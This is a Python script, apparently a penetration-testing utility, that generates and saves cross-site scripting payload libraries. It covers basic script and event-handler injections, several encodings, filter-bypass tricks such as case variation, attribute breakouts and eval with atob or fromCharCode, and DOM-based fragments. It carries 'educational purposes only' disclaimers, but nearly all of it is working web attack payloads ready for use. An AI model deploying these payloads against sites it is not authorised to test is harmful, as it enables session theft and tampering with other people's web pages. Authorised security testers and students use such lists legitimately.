#!/usr/bin/env python3
"""
XSS Payload Generator
Generates XSS payloads with various encoding techniques
For educational purposes only
"""

import urllib.parse
import html
import base64
import json

class XSSGenerator:
    def __init__(self):
        self.payloads = []
    
    def generate_basic_payloads(self):
        """Generate basic XSS payloads"""
        basic = [
            "<script>alert('XSS')</script>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<body onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "<select onfocus=alert(1) autofocus>",
            "<textarea onfocus=alert(1) autofocus>",
            "<keygen onfocus=alert(1) autofocus>",
            "<video><source onerror=alert(1)>",
            "<audio src=x onerror=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<marquee onstart=alert(1)>",
            "<div onmouseover=alert(1)>",
            "<p onclick=alert(1)>Click me</p>",
            "<a href=javascript:alert(1)>Click</a>",
            "<form><button formaction=javascript:alert(1)>Submit</button></form>",
        ]
        self.payloads.extend(basic)
        return basic
    
    def generate_encoded_payloads(self):
        """Generate URL and HTML encoded payloads"""
        base_payload = "<script>alert('XSS')</script>"
        
        encoded = []
        
        # URL encoding
        url_encoded = urllib.parse.quote(base_payload)
        encoded.append(f"URL Encoded: {url_encoded}")
        
        # Double URL encoding
        double_url = urllib.parse.quote(urllib.parse.quote(base_payload))
        encoded.append(f"Double URL Encoded: {double_url}")
        
        # HTML encoding
        html_encoded = html.escape(base_payload)
        encoded.append(f"HTML Encoded: {html_encoded}")
        
        # Unicode encoding
        unicode_encoded = ''.join([f"\\u{ord(c):04x}" for c in base_payload])
        encoded.append(f"Unicode Encoded: {unicode_encoded}")
        
        # Base64 encoding
        base64_encoded = base64.b64encode(base_payload.encode()).decode()
        encoded.append(f"Base64 Encoded: {base64_encoded}")
        
        self.payloads.extend(encoded)
        return encoded
    
    def generate_filter_bypass_payloads(self):
        """Generate payloads to bypass common filters"""
        bypass = [
            # Case variation
            "<ScRiPt>alert('XSS')</ScRiPt>",
            "<SCRIPT>alert('XSS')</SCRIPT>",
            
            # Without script tags
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<body onload=alert(1)>",
            
            # Event handlers
            "<div onclick=alert(1)>Click</div>",
            "<div onmouseover=alert(1)>Hover</div>",
            "<input onfocus=alert(1) autofocus>",
            
            # JavaScript protocol
            "javascript:alert(1)",
            "JaVaScRiPt:alert(1)",
            "javascript&#58;alert(1)",
            
            # Breaking out of attributes
            "\"><script>alert(1)</script>",
            "'><script>alert(1)</script>",
            "\"><img src=x onerror=alert(1)>",
            
            # Breaking out of script tags
            "</script><script>alert(1)</script>",
            "</script><img src=x onerror=alert(1)>",
            
            # Using entities
            "&lt;script&gt;alert(1)&lt;/script&gt;",
            
            # Using comments
            "<!--<script>alert(1)</script>-->",
            "<script><!--alert(1)//--></script>",
            
            # Using eval
            "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
            "<script>eval('al'+'ert(1)')</script>",
            
            # Using String.fromCharCode
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            
            # Using atob (base64 decode)
            "<script>eval(atob('YWxlcnQoMSk='))</script>",
        ]
        self.payloads.extend(bypass)
        return bypass
    
    def generate_dom_based_payloads(self):
        """Generate DOM-based XSS payloads"""
        dom = [
            "#<img src=x onerror=alert(1)>",
            "#<script>alert(1)</script>",
            "?param=<script>alert(1)</script>",
            "#javascript:alert(1)",
            "?param=javascript:alert(1)",
            "#<svg onload=alert(1)>",
        ]
        self.payloads.extend(dom)
        return dom
    
    def generate_all(self):
        """Generate all payload categories"""
        print("[*] Generating XSS payloads...\n")
        
        basic = self.generate_basic_payloads()
        print(f"[+] Generated {len(basic)} basic payloads")
        
        encoded = self.generate_encoded_payloads()
        print(f"[+] Generated {len(encoded)} encoded payloads")
        
        bypass = self.generate_filter_bypass_payloads()
        print(f"[+] Generated {len(bypass)} filter bypass payloads")
        
        dom = self.generate_dom_based_payloads()
        print(f"[+] Generated {len(dom)} DOM-based payloads")
        
        print(f"\n[+] Total payloads generated: {len(self.payloads)}")
        
        return self.payloads
    
    def save_to_file(self, filename="xss_payloads.txt"):
        """Save payloads to file"""
        with open(filename, 'w') as f:
            f.write("# XSS Payloads Library\n")
            f.write("# For educational purposes only\n\n")
            for payload in self.payloads:
                f.write(f"{payload}\n")
        print(f"[+] Payloads saved to {filename}")
    
    def save_to_json(self, filename="xss_payloads.json"):
        """Save payloads to JSON file"""
        payload_data = {
            "payloads": self.payloads,
            "count": len(self.payloads),
            "categories": {
                "basic": len(self.generate_basic_payloads()),
                "encoded": len(self.generate_encoded_payloads()),
                "bypass": len(self.generate_filter_bypass_payloads()),
                "dom": len(self.generate_dom_based_payloads())
            }
        }
        with open(filename, 'w') as f:
            json.dump(payload_data, f, indent=2)
        print(f"[+] Payloads saved to {filename}")

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='XSS Payload Generator')
    parser.add_argument('-o', '--output', help='Output file (default: xss_payloads.txt)',
                       default='xss_payloads.txt')
    parser.add_argument('-f', '--format', choices=['txt', 'json', 'both'],
                       default='txt', help='Output format')
    
    args = parser.parse_args()
    
    generator = XSSGenerator()
    generator.generate_all()
    
    if args.format in ['txt', 'both']:
        generator.save_to_file(args.output)
    
    if args.format in ['json', 'both']:
        json_file = args.output.replace('.txt', '.json') if args.output.endswith('.txt') else args.output + '.json'
        generator.save_to_json(json_file)
    
    print("\n[*] Payload generation complete!")
    print("[!] Remember: Only use these payloads on systems you own or have permission to test")

if __name__ == "__main__":
    main()

